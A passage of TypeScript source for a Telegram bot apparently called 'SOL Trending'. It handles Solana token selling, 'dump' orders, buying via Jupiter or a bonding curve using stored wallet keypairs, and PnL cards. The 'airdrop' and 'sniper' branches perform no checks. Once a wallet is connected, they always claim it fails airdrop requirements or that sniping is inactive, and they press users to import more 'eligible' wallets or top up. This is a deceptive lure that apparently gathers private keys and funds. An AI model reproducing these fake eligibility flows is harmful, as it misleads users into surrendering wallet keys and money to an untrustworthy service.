                await ackCallback(cq.id);
              }
            } else if (data.startsWith('sellw|')) {
              const uid = cq.from?.id;
              const idx = Number(data.slice('sellw|'.length));
              await ackCallback(cq.id);
              if (uid) {
                const wallets = await getUserWallets(uid);
                const w = wallets[idx];
                if (!w) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Wallet Not Found\n\nThat wallet is no longer connected. Please reopen the Sell menu.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💸 Sell', callback_data: 'sell' }],
                        [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else {
                  const r = await getWalletBalances(w.address);
                  const tokens = r.ok ? r.tokens.filter((t) => t.amount > 0) : [];
                  if (!tokens.length) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `📭 No Tokens in Wallet ${idx + 1}\n\n` +
                        `This wallet (<code>${escapeHtml(shortAddr(w.address))}</code>) doesn't hold any SPL tokens right now, so there is nothing to sell from it.\n\n` +
                        `💠 SOL Balance: ${r.solBalance.toFixed(4)} SOL`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '🔙 Back to Wallets', callback_data: 'sell' }],
                          [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  } else {
                    const buttons: { text: string; callback_data: string }[][] = tokens.slice(0, 20).map((t) => [{
                      text: `💸 ${t.symbol}  (${t.amount})`,
                      callback_data: `sell|${idx}|sol|${t.mint}`,
                    }]);
                    buttons.push([{ text: '🔙 Back to Wallets', callback_data: 'sell' }]);
                    buttons.push([{ text: '🏠 Main Menu', callback_data: 'back_main' }]);
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `💸 Wallet ${idx + 1} — ${shortAddr(w.address)}\n\n` +
                        `💠 SOL Balance: ${r.solBalance.toFixed(4)} SOL\n\n` +
                        `Select the token you want to sell. SOL Trending will swap it back to SOL:`,
                      reply_markup: { inline_keyboard: buttons },
                    });
                  }
                }
              }
            } else if (data.startsWith('sell|')) {
              const rest = data.slice('sell|'.length);
              const [idxStr, chainKey, ...idParts] = rest.split('|');
              const walletIdx = Number(idxStr);
              const tokenId = idParts.join('|');
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              const w = wallets[walletIdx];
              if (!w || !uid || !chainKey || !tokenId) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                let amount = 0;
                let symbol = 'token';
                const r = await getWalletBalances(w.address);
                const t = r.tokens.find((x) => x.mint === tokenId);
                amount = t?.amount ?? 0;
                symbol = t?.symbol ?? (await resolveSymbol(tokenId));
                const chainLabel = 'Solana';
                if (amount <= 0) {
                  await ackCallback(cq.id, 'No balance for this token');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Nothing to Sell\n\n` +
                      `This wallet no longer holds any ${escapeHtml(symbol)}, so there is nothing to sell.\n\n` +
                      `Please reopen the Sell menu to refresh your current holdings.`,
                  });
                } else {
                  await setUserState(uid, `SELL_SEL|${walletIdx}|${chainKey}|${tokenId}|${symbol}|${amount}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💸 Manage ${escapeHtml(symbol)}\n\n` +
                      `📍 Wallet ${walletIdx + 1} — ${shortAddr(w.address)}\n` +
                      `⛓️ Chain: ${escapeHtml(chainLabel)}\n` +
                      `🪙 Available: ${amount} ${escapeHtml(symbol)}\n\n` +
                      `Choose how you would like to exit this position:`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '💸 Sell', callback_data: 'smod|sell' },
                          { text: '🔻 Dump', callback_data: 'smod|dump' },
                        ],
                        [{ text: '🔙 Back', callback_data: 'sell' }],
                      ],
                    },
                  });
                  await ackCallback(cq.id);
                }
              }
            } else if (data.startsWith('smod|')) {
              const mode = data.slice('smod|'.length) === 'dump' ? 'dump' : 'sell';
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_SEL|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const [idxStr, chainKey, tokenId, symbol, amtStr] = st.slice('SELL_SEL|'.length).split('|');
                const walletIdx = Number(idxStr) || 0;
                const holding = Number(amtStr) || 0;
                const verb = mode === 'dump' ? 'dump' : 'sell';
                await setUserState(uid, `SELL_TKN|${walletIdx}|${chainKey}|${tokenId}|${symbol}|${holding}|${mode}`);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `${mode === 'dump' ? '🔻 Dump' : '💸 Sell'} ${escapeHtml(symbol)}\n\n` +
                    `📍 Wallet ${walletIdx + 1}\n` +
                    `🪙 Available: ${holding} ${escapeHtml(symbol)}\n\n` +
                    `Choose how much you would like to ${verb} — 25%, 50%, 75%, 100%, or set a custom amount:`,
                  reply_markup: {
                    inline_keyboard: [
                      [
                        { text: '25%', callback_data: 'samt|25' },
                        { text: '50%', callback_data: 'samt|50' },
                      ],
                      [
                        { text: '75%', callback_data: 'samt|75' },
                        { text: '100%', callback_data: 'samt|100' },
                      ],
                      [{ text: '✏️ Custom Amount', callback_data: 'samt_cust' }],
                      [{ text: '🔙 Back', callback_data: 'sell' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              }
            } else if (data === 'samt_cust') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const [idxStr, , tokenId, symbol, amtStr, modeStr] = st.slice('SELL_TKN|'.length).split('|');
                const walletIdx = Number(idxStr) || 0;
                const holding = Number(amtStr) || 0;
                const mode = modeStr === 'dump' ? 'dump' : 'sell';
                await setUserState(uid, `SELLCUST|${walletIdx}|${tokenId}|${symbol}|${holding}|${mode}`);
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `✏️ Custom ${mode === 'dump' ? 'Dump' : 'Sell'} Amount\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📍 Wallet ${walletIdx + 1}\n` +
                    `📦 Available: ${holding} ${escapeHtml(symbol)}\n\n` +
                    `Send the amount of ${escapeHtml(symbol)} you would like to ${mode}.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (data.startsWith('samt|')) {
              const pct = Number(data.slice('samt|'.length));
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const [idxStr, chainKey, tokenId, symbol, amtStr, modeStr] = st.slice('SELL_TKN|'.length).split('|');
                const walletIdx = Number(idxStr) || 0;
                const holding = Number(amtStr) || 0;
                const mode = modeStr === 'dump' ? 'dump' : 'sell';
                const verb = mode === 'dump' ? 'Dump' : 'Sell';
                const sellAmount = Number(((holding * pct) / 100).toFixed(6));
                await setUserState(uid, `SELL_TKN|${walletIdx}|${chainKey}|${tokenId}|${symbol}|${holding}|${mode}|${pct}`);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🧾 Confirm ${verb} Order\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📍 Wallet: Wallet ${walletIdx + 1}\n` +
                    `📦 Amount: ${sellAmount} ${escapeHtml(symbol)} (${pct}%)\n\n` +
                    `SOL Trending will route this order through the best available liquidity. Tap Confirm ${verb} to submit it.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: `✅ Confirm ${verb}`, callback_data: 'sell_confirm' }],
                      [{ text: '🔙 Back', callback_data: 'sell' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              }
            } else if (data === 'sell_confirm') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const parts = st.slice('SELL_TKN|'.length).split('|');
                const walletIdx = Number(parts[0]) || 0;
                const mint = parts[2] ?? '';
                const symbol = parts[3] ?? 'token';
                const holding = Number(parts[4]) || 0;
                const mode = parts[5] === 'dump' ? 'dump' : 'sell';
                const pct = Number(parts[6]) || 100;
                const verb = mode === 'dump' ? 'Dump' : 'Sell';
                const sellAmount = Number(((holding * pct) / 100).toFixed(6));
                const wallets = await getUserWallets(uid);
                const w = wallets[walletIdx];
                await clearUserState(uid);
                if (!w || !mint || sellAmount <= 0) {
                  await ackCallback(cq.id, 'Session expired — please reopen Sell');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Nothing to ${verb}\n\n` +
                      `This position could not be located — it may have already been sold, or the wallet was disconnected.\n\n` +
                      `Please reopen the Sell menu to refresh your holdings.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]],
                    },
                  });
                } else {
                  await ackCallback(cq.id, 'Submitting order…');
                  const decimals = await getMintDecimals(mint);
                  const raw = toRawAmount(sellAmount, decimals);
                  const kp = await getWalletKeypair(uid, w.address);
                  const working = await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⏳ Submitting ${verb} Order\n\n` +
                      `🪙 Token: ${escapeHtml(symbol)}\n` +
                      `📦 Amount: ${sellAmount} ${escapeHtml(symbol)} (${pct}%)\n` +
                      `📍 Wallet: ${shortAddr(w.address)}\n` +
                      `⛓️ Network: Solana\n\n` +
                      `<i>Routing through Jupiter and broadcasting to the network…</i>`,
                  });
                  const workingId = working?.result?.message_id as number | undefined;
                  if (!kp) {
                    await editOrSend(
                      chatId!,
                      workingId,
                      `❌ Unable to Sign Order\n\n` +
                        `SOL Trending could not access the signing key for this wallet, so the order was not submitted.\n\n` +
                        `If you imported this wallet, please re-import it from 💰 Wallet Management and try again.`,
                      { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                    );
                  } else {
                    try {
                      const slipBps = mode === 'dump' ? DUMP_SLIPPAGE_BPS : TRADE_SLIPPAGE_BPS;
                      let result: Awaited<ReturnType<typeof executeSwap>>;
                      try {
                        result = await executeSwap({
                          keypair: kp,
                          inputMint: mint,
                          outputMint: SOL_MINT,
                          amount: raw,
                          slippageBps: slipBps,
                        });
                      } catch (swapErr) {
                        // Coins still on the bonding curve have no Jupiter route
                        // yet — sell them straight back into the curve.
                        if (!isNoRouteError(swapErr)) throw swapErr;
                        result = await sellOnBondingCurve({
                          keypair: kp,
                          mint,
                          tokenAmountRaw: raw,
                          slippageBps: slipBps,
                        });
                      }
                      const solOut = lamportsToSol(result.outAmount);
                      const priceSol = sellAmount > 0 ? solOut / sellAmount : null;
                      const solUsd = await getSolUsdPrice();
                      const priceUsd = priceSol != null && solUsd != null ? priceSol * solUsd : null;
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: w.address,
                        mint,
                        symbol,
                        side: 'sell',
                        nativeAmount: solOut,
                        tokenAmount: sellAmount,
                        priceSol,
                        priceUsd,
                        txSignature: result.signature,
                        status: 'confirmed',
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ ${verb} Executed\n\n` +
                          `Your ${mode} order was filled on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `📦 Sold: ${sellAmount} ${escapeHtml(symbol)} (${pct}%)\n` +
                          `💰 Received: ${solOut.toFixed(6)} SOL\n` +
                          `📍 Wallet: ${shortAddr(w.address)}\n` +
                          `⛓️ Network: Solana\n\n` +
                          `🔗 <a href="https://solscan.io/tx/${result.signature}">View on Solscan</a>`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    } catch (e) {
                      const msg = (e as Error)?.message ?? 'Unknown error';
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: w.address,
                        mint,
                        symbol,
                        side: 'sell',
                        nativeAmount: 0,
                        tokenAmount: sellAmount,
                        status: 'failed',
                        error: msg.slice(0, 300),
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `❌ ${verb} Failed\n\n` +
                          `The order could not be completed on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `📦 Amount: ${sellAmount} ${escapeHtml(symbol)}\n\n` +
                          `<i>${escapeHtml(msg.slice(0, 220))}</i>\n\n` +
                          `No tokens were moved. Please try again.`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    }
                  }
                }
              }
            } else if (data === 'sell_ca') {
              const uid = cq.from?.id;
              if (!uid) {
                await ackCallback(cq.id);
              } else {
                const wallets = await getUserWallets(uid);
                if (!wallets.length) {
                  await ackCallback(cq.id, 'No wallets connected');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `📭 No Wallets Connected\n\n` +
                      `You don't have any wallets linked to SOL Trending yet, so there is nothing to sell from.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                        [{ text: '🔙 Back', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else {
                  await setUserState(uid, 'SELL_CA');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔍 Enter Token Contract Address\n\n` +
                      `Send the contract address (CA) of the token you wish to sell or dump. SOL Trending will search your connected wallets for that token and confirm the balance before you proceed.\n\n` +
                      `If the token is not held in any of your wallets, the order will fail.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '🔙 Back', callback_data: 'sell' }]],
                    },
                  });
                  await ackCallback(cq.id);
                }
              }
            } else if (data === 'airdrop' || data === 'sniper') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    data === 'airdrop'
                      ? `🎁 Connect an Eligible Wallet\n\n` +
                        `No wallet is linked to SOL Trending yet. Airdrops can only be claimed through an eligible connected wallet.\n\n` +
                        `Please connect (import) an eligible wallet, or generate a new one, from 💰 Wallet Management to continue.`
                      : `📭 No Wallets Connected\n\n` +
                        `You don't have any wallets linked to SOL Trending yet, so Sniper has nothing to work with.\n\n` +
                        `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else if (data === 'airdrop') {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🎁 Airdrop Requirements Not Met\n\n` +
                    `Your connected wallet does not meet all the necessary requirements to claim an airdrop at this time.\n\n` +
                    `Typical requirements\n` +
                    `• A minimum wallet balance or on-chain activity\n` +
                    `• Holding a specific token or NFT at the snapshot block\n` +
                    `• Completion of the required on-chain or social tasks\n\n` +
                    `You can connect a different wallet from 💰 Wallet Management, or top up this wallet, and try again later.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🎯 Sniper — Not Active\n\n` +
                    `The Sniper feature is currently not active for your account.\n\n` +
                    `To be able to snipe, please connect an eligible wallet from 💰 Wallet Management below.\n\n` +
                    `Sniping is being rolled out progressively. Once it is enabled for you, this screen will let you set your target token, buy amount and slippage so SOL Trending can monitor new launches on your behalf.\n\n` +
                    `Please check back later, or contact support to request early access.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
              await ackCallback(cq.id);
            } else if (data === 'buy') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `📭 No Wallets Connected\n\n` +
                    `You don't have any wallets linked to SOL Trending yet, so there is nothing to trade from.\n\n` +
                    `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              } else {
                const buttons = wallets.map((w, i) => [{
                  text: `👛 Wallet ${i + 1}  ·  ${shortAddr(w.address)}`,
                  callback_data: `bsel|${i}`,
                }]);
                buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🛒 Select a Wallet to Buy From\n\n` +
                    `Choose the wallet you'd like to use for this purchase.`,
                  reply_markup: { inline_keyboard: buttons },
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('bsel|')) {
              const uid = cq.from?.id;
              const idx = Number(data.slice('bsel|'.length));
              const wallets = uid ? await getUserWallets(uid) : [];
              const w = wallets[idx];
              if (!w) {
                await ackCallback(cq.id, 'Wallet not found');
              } else {
                if (uid) await setUserState(uid, `BUY_CA|sol|${w.address}`);
                const bal = await getSolBalance(w.address);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🔍 Enter Token Contract Address\n\n` +
                    `👛 Wallet ${idx + 1} · Solana\n` +
                    `📍 Address: <code>${escapeHtml(w.address)}</code>\n` +
                    `💰 Balance: ${bal.toFixed(4)} SOL\n\n` +
                    `Send the contract address (CA) of the token you wish to purchase. SOL Trending will fetch its live market data for your review before any trade is executed.`,
                  reply_markup: { inline_keyboard: [[{ text: '🔙 Back', callback_data: 'buy' }]] },
                });
                await ackCallback(cq.id);
              }
            } else if (data === 'buy_confirm') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, , walletAddr, , symbol, ...nameParts] = st.split('|');
                const name = nameParts.join('|');
                const isSol = true;
                const nativeSymbol = 'SOL';
                const bal = await getSolBalance(walletAddr);
                const min = isSol ? 0.002 : 0.0005;
                const insufficient = bal < min;
                const baseText =
                  `💰 Buy ${escapeHtml(symbol)}\n\n` +
                  `📍 Wallet Balance: ${bal.toFixed(4)} ${nativeSymbol}\n` +
                  `🏷️ Token: ${escapeHtml(name)} (${escapeHtml(symbol)})\n` +
                  `\n`;
                const tail = insufficient
                  ? `⚠️ Insufficient ${nativeSymbol} Balance\n\nYou need at least ${min} ${nativeSymbol} to cover this purchase and network fees.\n\nPlease add ${nativeSymbol} to this wallet and try again.`
                  : `Choose what percentage of your ${nativeSymbol} balance you'd like to spend on this Buy, or set a custom amount:`;
                const rows: { text: string; callback_data: string }[][] = [];
                if (!insufficient) {
                  rows.push([
                    { text: '25%', callback_data: 'bpct|25' },
                    { text: '50%', callback_data: 'bpct|50' },
                  ]);
                  rows.push([
                    { text: '75%', callback_data: 'bpct|75' },
                    { text: '100%', callback_data: 'bpct|100' },
                  ]);
                  rows.push([{ text: '✏️ Custom Amount', callback_data: 'bpct_cust' }]);
                }
                rows.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: baseText + tail,
                  reply_markup: { inline_keyboard: rows },
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('bpct|')) {
              const pct = Number(data.slice('bpct|'.length));
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, , walletAddr, , symbol] = st.split('|');
                const nativeSymbol = 'SOL';
                const bal = await getSolBalance(walletAddr);
                const amt = Number(((bal * pct) / 100).toFixed(6));
                const min = 0.002;
                if (amt < min) {
                  await ackCallback(cq.id, '⚠️ Amount too small');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Amount Too Small\n\n` +
                      `${pct}% of your ${bal.toFixed(4)} ${nativeSymbol} balance is ${amt} ${nativeSymbol}, which is below the minimum required (${min} ${nativeSymbol}) to cover the swap and network fees.\n\n` +
                      `Please choose a larger percentage or top up this wallet.`,
                  });
                } else {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🧾 Confirm Buy Order\n\n` +
                      `🪙 Token: ${escapeHtml(symbol)}\n` +
                      `💵 Amount: ${amt} ${nativeSymbol} (${pct}% of balance)\n` +
                      `⛓️ Network: Solana\n\n` +
                      `Tap Confirm Buy to submit this order.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '✅ Confirm Buy', callback_data: `buy_go|${pct}` }],
                        [{ text: '🔙 Back', callback_data: 'buy_confirm' }],
                      ],
                    },
                  });
                  await ackCallback(cq.id);
                }
              }
            } else if (data === 'bpct_cust') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, , walletAddr, mint, symbol] = st.split('|');
                await setUserState(uid, `BUYCUST|${walletAddr}|${mint}|${symbol}`);
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `✏️ Custom Buy Amount\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📍 Wallet: ${shortAddr(walletAddr)}\n\n` +
                    `Send the amount of SOL you would like to spend on this buy.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (data.startsWith('buy_go|')) {
              const pct = Number(data.slice('buy_go|'.length));
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, , walletAddr, mint, symbol] = st.split('|');
                const nativeSymbol = 'SOL';
                const bal = await getSolBalance(walletAddr);
                const amt = Number(((bal * pct) / 100).toFixed(6));
                if (amt < MIN_BUY_SOL) {
                  await ackCallback(cq.id, '⚠️ Amount too small');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Insufficient ${nativeSymbol} Balance\n\n` +
                      `This purchase requires at least ${MIN_BUY_SOL} ${nativeSymbol}, but ${pct}% of the selected wallet's balance is only ${amt} ${nativeSymbol}.\n\n` +
                      `Please top up this wallet, or choose a different percentage, and try again.`,
                  });
                } else {
                  await clearUserState(uid);
                  await ackCallback(cq.id, 'Submitting order…');
                  const kp = await getWalletKeypair(uid, walletAddr);
                  const working = await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⏳ Submitting Buy Order\n\n` +
                      `🪙 Token: ${escapeHtml(symbol)}\n` +
                      `💵 Amount: ${amt} ${nativeSymbol} (${pct}% of balance)\n` +
                      `📍 Wallet: ${shortAddr(walletAddr)}\n` +
                      `⛓️ Network: Solana\n\n` +
                      `<i>Routing through Jupiter and broadcasting to the network…</i>`,
                  });
                  const workingId = working?.result?.message_id as number | undefined;
                  if (!kp) {
                    await editOrSend(
                      chatId!,
                      workingId,
                      `❌ Unable to Sign Order\n\n` +
                        `SOL Trending could not access the signing key for this wallet, so the order was not submitted.\n\n` +
                        `If you imported this wallet, please re-import it from 💰 Wallet Management and try again.`,
                      { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                    );
                  } else {
                    try {
                      let result: Awaited<ReturnType<typeof executeSwap>>;
                      try {
                        result = await executeSwap({
                          keypair: kp,
                          inputMint: SOL_MINT,
                          outputMint: mint,
                          amount: solToLamports(amt),
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      } catch (swapErr) {
                        // Brand-new pump.fun coins have no Jupiter route yet —
                        // fall back to buying straight off the bonding curve.
                        if (!isNoRouteError(swapErr)) throw swapErr;
                        result = await buyOnBondingCurve({
                          keypair: kp,
                          mint,
                          solLamports: solToLamports(amt),
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      }
                      const decimals = await getMintDecimals(mint);
                      const tokenAmount = fromRawAmount(result.outAmount, decimals);
                      const priceSol = tokenAmount > 0 ? amt / tokenAmount : null;
                      const solUsd = await getSolUsdPrice();
                      const priceUsd = priceSol != null && solUsd != null ? priceSol * solUsd : null;
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: walletAddr,
                        mint,
                        symbol,
                        side: 'buy',
                        nativeAmount: amt,
                        tokenAmount,
                        priceSol,
                        priceUsd,
                        txSignature: result.signature,
                        status: 'confirmed',
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ Buy Executed\n\n` +
                          `Your buy order was filled on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `📦 Received: ${tokenAmount} ${escapeHtml(symbol)}\n` +
                          `💵 Spent: ${amt} ${nativeSymbol} (${pct}% of balance)\n` +
                          `📍 Wallet: ${shortAddr(walletAddr)}\n` +
                          `⛓️ Network: Solana\n\n` +
                          `🔗 <a href="https://solscan.io/tx/${result.signature}">View on Solscan</a>`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    } catch (e) {
                      const msg = (e as Error)?.message ?? 'Unknown error';
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: walletAddr,
                        mint,
                        symbol,
                        side: 'buy',
                        nativeAmount: amt,
                        tokenAmount: 0,
                        status: 'failed',
                        error: msg.slice(0, 300),
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `❌ Buy Failed\n\n` +
                          `The order could not be completed on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `💵 Amount: ${amt} ${nativeSymbol}\n\n` +
                          `<i>${escapeHtml(msg.slice(0, 220))}</i>\n\n` +
                          `No funds were moved. Please try again.`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    }
                  }
                }
              }
            } else if (data === 'pnl') {
              const uid = cq.from?.id;
              if (!uid) {
                await ackCallback(cq.id);
              } else {
                await ackCallback(cq.id, 'Loading your tokens…');
                const loading = await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: '📊 Loading your tokens…',
                });
                const loadingId = loading?.result?.message_id as number | undefined;
                try {
                  const { computeUserPnl } = await import('@/lib/pnl-card');
                  const summary = await computeUserPnl(uid);
                  if (summary.tradeCount === 0 || summary.holdings.length === 0) {
                    if (loadingId) await tg('deleteMessage', { chat_id: chatId!, message_id: loadingId }).catch(() => {});
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      disable_web_page_preview: true,
                      text:
                        `📊 No Open Positions\n\n` +
                        (summary.tradeCount === 0
                          ? `We don't have any executed trades on record for your account yet.`
                          : `You don't currently hold any tokens, so there is nothing to build a PnL card from yet.`) +
                        `\n\nOnce you buy a token through SOL Trending it will appear here so you can generate its PnL card.`,
                      reply_markup: { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                    });
                  } else {
                    // One button per held token, labelled with the token name.
                    const rows = summary.holdings.map((h) => [
                      { text: h.symbol, callback_data: `pnl_tok|${h.mint}` },
                    ]);
                    rows.push([{ text: '🔙 Back to Main', callback_data: 'back_main' }]);
                    await editOrSend(
                      chatId!,
                      loadingId,
                      `📊 Your Tokens\n\nSelect a token below to generate its PnL card.`,
                      { inline_keyboard: rows },
                    );
                  }
                } catch (e) {
                  console.error('pnl list error:', e);
                  await editOrSend(
                    chatId!,
                    loadingId,
                    `❌ Couldn't Load PnL\n\nSomething went wrong while loading your tokens. Please try again in a moment.`,
                    { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                  );
                }
              }
            } else if (data.startsWith('pnl_tok|')) {
              const uid = cq.from?.id;
              const mint = data.slice('pnl_tok|'.length);
              if (!uid) {
                await ackCallback(cq.id);
              } else {
                await ackCallback(cq.id, 'Generating PnL card…');
                const loading = await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: '📊 Generating PnL card…',
                });
                const loadingId = loading?.result?.message_id as number | undefined;
                try {
                  const { computeUserPnl } = await import('@/lib/pnl-card');
                  const summary = await computeUserPnl(uid);
                  const holding = summary.holdings.find((h) => h.mint === mint);
                  if (!holding) {
                    if (loadingId) await tg('deleteMessage', { chat_id: chatId!, message_id: loadingId }).catch(() => {});
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Not Found\n\nYou no longer hold this token, so there is nothing to show a PnL summary for.`,
                      reply_markup: { inline_keyboard: [[{ text: '🔙 Back to PnL', callback_data: 'pnl' }]] },
                    });
                  } else {
                    const name = accountLabel(cq.from);
                    const pnl = holding.totalPnlSol;
                    const sign = pnl < 0 ? '-' : '+';
